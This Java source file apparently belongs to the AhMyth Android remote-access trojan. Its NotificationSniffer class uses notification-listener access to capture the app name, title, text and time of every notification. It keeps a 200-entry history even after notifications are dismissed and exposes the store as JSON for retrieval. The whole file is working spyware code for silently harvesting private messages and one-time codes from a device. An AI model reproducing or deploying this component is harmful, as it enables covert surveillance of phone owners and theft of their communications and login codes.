package ahmyth.mine.king.ahmyth;

import android.app.Notification;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

import org.json.JSONArray;
import org.json.JSONObject;

import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

/**
 * Collects live notifications via NotificationListenerService.
 * The user must grant "Notification access" once (Settings -> Notifications access).
 * Requires BIND_NOTIFICATION_LISTENER_SERVICE (declared in the manifest).
 */
public class NotificationSniffer extends NotificationListenerService {

    private static final int MAX_STORED = 200;
    private static final List<JSONObject> stored = new ArrayList<>();

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            Notification n = sbn.getNotification();
            if (n == null) return;

            CharSequence title = null, text = null;
            if (n.extras != null) {
                title = n.extras.getCharSequence(Notification.EXTRA_TITLE);
                text = n.extras.getCharSequence(Notification.EXTRA_TEXT);
            }

            JSONObject jo = new JSONObject();
            jo.put("pkg", sbn.getPackageName());
            jo.put("title", title == null ? "" : title.toString());
            jo.put("text", text == null ? "" : text.toString());
            jo.put("time", new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                    .format(new Date(sbn.getPostTime())));
            jo.put("ongoing", sbn.isOngoing());

            synchronized (stored) {
                stored.add(0, jo);
                while (stored.size() > MAX_STORED)
                    stored.remove(stored.size() - 1);
            }
        } catch (Exception ignored) {
        }
    }

    @Override
    public void onNotificationRemoved(StatusBarNotification sbn) {
        // keep them in the store: we want a history, not a mirror
    }

    /** Return the collected notifications as JSON */
    public static JSONObject getNotifications() {
        JSONObject out = new JSONObject();
        JSONArray list = new JSONArray();
        synchronized (stored) {
            for (JSONObject jo : stored)
                list.put(jo);
        }
        try {
            out.put("ntList", true);
            out.put("list", list);
        } catch (Exception ignored) {
        }
        return out;
    }
}